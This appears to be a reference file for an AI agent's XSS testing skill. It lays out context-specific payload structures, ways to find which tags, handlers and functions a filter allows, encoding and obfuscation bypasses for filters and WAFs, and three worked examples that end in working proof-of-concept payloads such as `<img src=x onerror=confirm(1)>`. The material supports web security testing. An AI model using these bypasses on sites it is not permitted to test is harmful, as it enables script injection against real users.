# XSS — Payloads and Worked Examples

Moved from `SKILL.md` to keep the main workflow under the skill-lint size limit. Use this file during Phase 6/7 and for examples.

## Phase 6: Payload Building (Smart Discovery + Balancing)

### Step 6a: Identify What You Need

Based on context, determine the payload structure:

| Context | Need | Example Structure |
|---------|------|-------------------|
| HTML body | New tag with event | `<tag event=code>` |
| Attribute (quoted) | Break quote + event OR new tag | `" event=code` or `"><tag event=code>` |
| Attribute (unquoted) | Space + event | ` event=code` |
| JavaScript string | Break string + code | `";code//` or `'-code-'` |
| href/src | Protocol | `javascript:code` |

### Step 6b: Smart Tag Discovery (If Needed)

**Don't test full payloads for each tag. Test tag names first:**

**Test 3 common tags:**
```
script    → reflected?
img       → reflected?
svg       → reflected?
```

**If all common blocked, you MUST consult `patterns-tags.md`** for less-common alternatives.

Then test 3 less-common tags from the reference:
```
body      → reflected?
details   → reflected?
input     → reflected?
```

**The reference file `patterns-tags.md` contains:**
- Tags that auto-fire vs need interaction
- Rarely-filtered tag alternatives
- Character requirements for each tag
- Tags that work without parentheses

**Stop Condition:** After testing 6 tags (3 common + 3 from reference) with no success → try `javascript:` protocol approach or consult `patterns-waf.md`.

### Step 6c: Smart Handler Discovery (If Needed)

**Test handler acceptance, not full payloads:**

**Test 3 common handlers:**
```
test" onmouseover    → reflected?
test" onerror        → reflected?
test" onload         → reflected?
```

**If blocked, test with fake handler to understand filter:**
```
test" onabc          → reflected?
```
- If `onabc` allowed → Blacklist filter. **MUST consult `patterns-handlers.md`** for uncommon handlers not in blacklist.
- If `onabc` blocked → Pattern filter blocks all `on*`. Try encoding/obfuscation or `javascript:` protocol.

**The reference file `patterns-handlers.md` contains:**
- Handlers that auto-fire without interaction
- Rarely-filtered handler alternatives  
- Handler + tag compatibility information
- Encoding techniques for handlers

**Stop Condition:** After fake handler test shows all `on*` blocked → skip handlers entirely, use `javascript:` protocol.

### Step 6d: Build the Payload Incrementally

Once you know which tag and handler work, build incrementally:

```
Step 1: <img           → reflected?
Step 2: <img src       → reflected?
Step 3: <img src=x     → reflected?
Step 4: <img src=x onerror   → reflected?
Step 5: <img src=x onerror=  → reflected?
Step 6: <img src=x onerror=alert  → reflected? (or alternative function)
Step 7: <img src=x onerror=alert(1)  → reflected?
Step 8: <img src=x onerror=alert(1)> → complete
```

This pinpoints exactly where filtering occurs if payload fails.

### Step 6e: Payload Balancing (CRITICAL!)

**A payload that breaks out but doesn't balance is a syntax error.**

**Balancing Rules:**

| What You Open | Must Close/Balance |
|---------------|-------------------|
| `"` (break attribute) | May need `"` at end to prevent syntax error |
| `'` (break attribute) | May need `'` at end |
| `<tag` | Need `>` to complete tag |
| `</script>` (break out) | Content after is now HTML |
| `{` in JS | May need `}` |
| `(` in JS | Need `)` |

**Balancing Examples:**

**Attribute context:** `<input value="INJECTION">`
```
Bad:  "><script>alert(1)</script>
      Results in: <input value=""><script>alert(1)</script>">
      The trailing "> causes issues

Good: "><script>alert(1)</script><x y="
      Results in: <input value=""><script>alert(1)</script><x y="">
      Clean syntax, no dangling quotes
```

**JavaScript context:** `var x = "INJECTION";`
```
Bad:  ";alert(1)//
      May work, but leaves potential issues

Good: ";alert(1);//
      Or: "-alert(1)-"
      Cleaner, handles the original quote
```

**Always verify:** After building payload, check the final HTML/JS syntax is valid.

### Step 6f: Function Selection

If `alert` is blocked, first try basic alternatives:
```
confirm(1)
prompt(1)
console.log(1)
```

**If these are also blocked, you MUST consult `patterns-functions.md`** for advanced alternatives.

**The reference file contains:**
- Alternative proof-of-execution functions
- Parentheses-free alternatives (template literals like `alert`1``)
- Encoded/obfuscated function names
- Ways to call functions without using their names directly

---

## Phase 7: Filter Analysis & Bypass (MUST Use Reference Files)

When payload building encounters blocks, analyze the filter type and **consult the appropriate reference file.**

### Filter Type → Mandatory Reference File

**You MUST read the appropriate reference file when encountering these blocks:**

| Symptom | Filter Type | MUST Read |
|---------|-------------|-----------|
| Specific characters encoded/stripped | Character filter | `patterns-encodings.md` |
| Tag names stripped (e.g., `<script>` → `<>`) | Tag blacklist | `patterns-tags.md` |
| Event handlers stripped | Handler blacklist | `patterns-handlers.md` |
| Function names stripped | Function blacklist | `patterns-functions.md` |
| Generic block page / WAF error | WAF | `patterns-waf.md` |
| Keywords blocked but components allowed | Pattern filter | Break pattern with encoding/comments |

**Do not attempt random bypasses. The reference files contain tested techniques.**

### The "Invalid Variant" Test

To understand if filter is blacklist or pattern-based:

**For handlers:**
- Test `onabc` (fake handler)
- Allowed → Blacklist (try uncommon real handlers)
- Blocked → Pattern (try encoding, different approach)

**For tags:**
- Test `<xss>` (fake tag)
- Allowed → Blacklist (try uncommon real tags)
- Blocked → Pattern (try encoding, protocol approach)

**For functions:**
- Test `xyzfunc(` (fake function pattern)
- Allowed → Specific functions blacklisted
- Blocked → Pattern matching on function call syntax

### Bypass Techniques Quick Reference

**Encoding (see `patterns-encodings.md`):**
```
URL: %3C %3E %22 %27
HTML: &#60; &#x3c; &lt;
Unicode: \u003c (JS context)
Double: %253C
```

**Obfuscation:**
```
Case: <ScRiPt>, OnMoUsEoVeR
Whitespace: <img%09src=x%09onerror=...>
Null byte: <scr%00ipt>
Comments: <scr<!---->ipt>
```

**Alternatives (see respective reference files):**
- Different tags: `patterns-tags.md`
- Different handlers: `patterns-handlers.md`
- Different functions: `patterns-functions.md`

### Stop Conditions

| Situation | After | Action |
|-----------|-------|--------|
| Encoding bypass attempts | 4-5 failures per char | Accept char blocked, adapt structure |
| Tag alternatives | 6 tags tested (3 common + 3 uncommon) | Try javascript: protocol |
| Handler alternatives | Fake handler blocked | Use javascript: protocol |
| Function alternatives | 4-5 alternatives fail | Use DOM modification as proof |
| All approaches | Exhausted | Document as heavily mitigated |

---


## Few-Shot Examples

### Example 1: Batch Testing with Tag Discovery

**SCENARIO:** Testing a search parameter that reflects user input.

**THINKING:** First confirm reflection with benign input, then count reflection points.

**ACTION:** Send `search=xsstest123`

**RESULT:** Response contains canary in 2 locations:
1. `<div class="results">xsstest123</div>` — HTML body context
2. `<input type="hidden" value="xsstest123">` — Attribute context

**THINKING:** Two reflections! HTML body context (Priority 1) is easier than attribute (Priority 4). I'll focus on the HTML body first.

**ACTION:** Batch test all special chars: `search=test"';/<>()!`-{}=`

**RESULT:** Response shows `test"';/<>()!`-{}=` — ALL characters reflected! Minimal filtering.

**THINKING:** Great, I have all chars I need. For HTML body, I need a tag. Let me test which tags are allowed.

**ACTION:** Test common tags: `search=<script`

**RESULT:** Response shows `<` — the word "script" was stripped!

**ACTION:** Test next common tag: `search=<img`

**RESULT:** Response shows `<img` — img tag is allowed!

**THINKING:** `<img>` works. Now test if event handlers work.

**ACTION:** `search=<img onerror`

**RESULT:** Response shows `<img onerror` — handler allowed!

**THINKING:** Looking good. Let me build incrementally then check function.

**ACTION:** `search=<img src=x onerror=alert`

**RESULT:** Response shows `<img src=x onerror=` — "alert" was stripped!

**THINKING:** "alert" is blacklisted. Per `patterns-functions.md`, I should try alternatives.

**ACTION:** `search=<img src=x onerror=confirm(1)>`

**RESULT:** Response shows complete payload. Testing in browser — JavaScript executes!

**CONCLUSION:** 
- Two reflection points found, attacked easier one (HTML body)
- Batch test showed all chars allowed
- `<script>` tag blocked, `<img>` allowed
- `alert` function blocked, `confirm` works
- Working payload: `<img src=x onerror=confirm(1)>`

---

### Example 2: Handling Encoded Characters with Alternative Breakout

**SCENARIO:** Testing a comment field that reflects in an HTML attribute.

**THINKING:** Confirm reflection first with benign input.

**ACTION:** Send `comment=xsstest456`

**RESULT:** Response contains `<input type="hidden" value="xsstest456">` — reflection in double-quoted attribute.

**THINKING:** I'm inside a double-quoted attribute. I need `"` to break out. Let me test.

**ACTION:** Send `comment=test"`

**RESULT:** Response contains `value="test&quot;"` — double quote is HTML encoded!

**THINKING:** Direct quote doesn't work. Let me try URL encoding.

**ACTION:** Send `comment=test%22`

**RESULT:** Response contains `value="test&quot;"` — still encoded. The application decodes URL encoding then HTML encodes the quote.

**THINKING:** What about double URL encoding?

**ACTION:** Send `comment=test%2522`

**RESULT:** Response contains `value="test%22"` — it shows `%22` literally. Single decode happened but no HTML encoding of the result. Not useful.

**THINKING:** Let me check other characters. Maybe I can close the tag without breaking the quote first.

**ACTION:** Send `comment=test>`

**RESULT:** Response contains `value="test>"` — greater-than is not encoded!

**ACTION:** Send `comment=test<`

**RESULT:** Response contains `value="test<"` — less-than is also not encoded!

**THINKING:** So I have `<` and `>` but not `"`. In attribute context, the structure is `<input ... value="INJECTION">`. If I inject `><img src=x onerror=...>`, browser might parse `>` as closing the input tag prematurely.

**ACTION:** Send `comment=><img src=x onerror=confirm(1)>`

**RESULT:** Response contains `value="><img src=x onerror=confirm(1)>"` — payload reflected.

**ACTION:** Test in browser.

**RESULT:** JavaScript executes! The browser parses the `>` as closing the input tag, then renders the img tag.

**CONCLUSION:** While quotes are encoded, `<` and `>` are not. Payload breaks out of the tag structure without needing to close the attribute properly. Working payload: `><img src=x onerror=confirm(1)>`

---

### Example 3: Identifying Blacklist vs Pattern Filter

**SCENARIO:** Testing a name parameter where event handlers are being stripped.

**THINKING:** Confirm reflection, identify context.

**ACTION:** Send `name=xsstest789`

**RESULT:** Response contains `<span id="user">xsstest789</span>` — HTML body context.

**ACTION:** Test characters: `name=test<>"`

**RESULT:** Response contains `test<>"` — all basic characters allowed.

**ACTION:** Build incrementally: `name=<img src=x onerror=confirm(1)>`

**RESULT:** Response contains `<img src=x =confirm(1)>` — "onerror" was stripped!

**THINKING:** The handler was stripped but not the whole payload. Let me test other handlers.

**ACTION:** Send `name=<img src=x onload=confirm(1)>`

**RESULT:** Response contains `<img src=x =confirm(1)>` — "onload" also stripped.

**ACTION:** Send `name=<img src=x onclick=confirm(1)>`

**RESULT:** Response contains `<img src=x =confirm(1)>` — "onclick" also stripped.

**THINKING:** Common handlers are being stripped. Is it a blacklist of known handlers, or does it block all `on*` patterns? This is a key question. Let me test with a fake handler that doesn't exist.

**ACTION:** Send `name=<img src=x onabc=confirm(1)>`

**RESULT:** Response contains `<img src=x onabc=confirm(1)>` — fake handler "onabc" is allowed!

**THINKING:** It's a blacklist, not a pattern match! The filter only blocks known event handlers. I need to find a real but uncommon handler that's not in their blacklist.

**ACTION:** Send `name=<img src=x onpointerenter=confirm(1)>`

**RESULT:** Response contains `<img src=x onpointerenter=confirm(1)>` — this handler is not in their blacklist!

**ACTION:** Test in browser (need to trigger pointer enter event by moving mouse over element).

**RESULT:** Moving mouse over the image triggers JavaScript execution.

**CONCLUSION:** Filter uses a blacklist of common event handlers (onerror, onload, onclick, etc.) but misses less common ones like onpointerenter. Working payload: `<img src=x onpointerenter=confirm(1)>` (requires mouse interaction)

**FURTHER OPTIMIZATION:** For auto-execution without user interaction, could check `patterns-handlers.md` for handlers that auto-fire, filtering out any that match the blacklist pattern (common handlers). Candidates might include: `onanimationend`, `ontransitionend` with CSS, or `onfocus` with `autofocus` attribute.

---
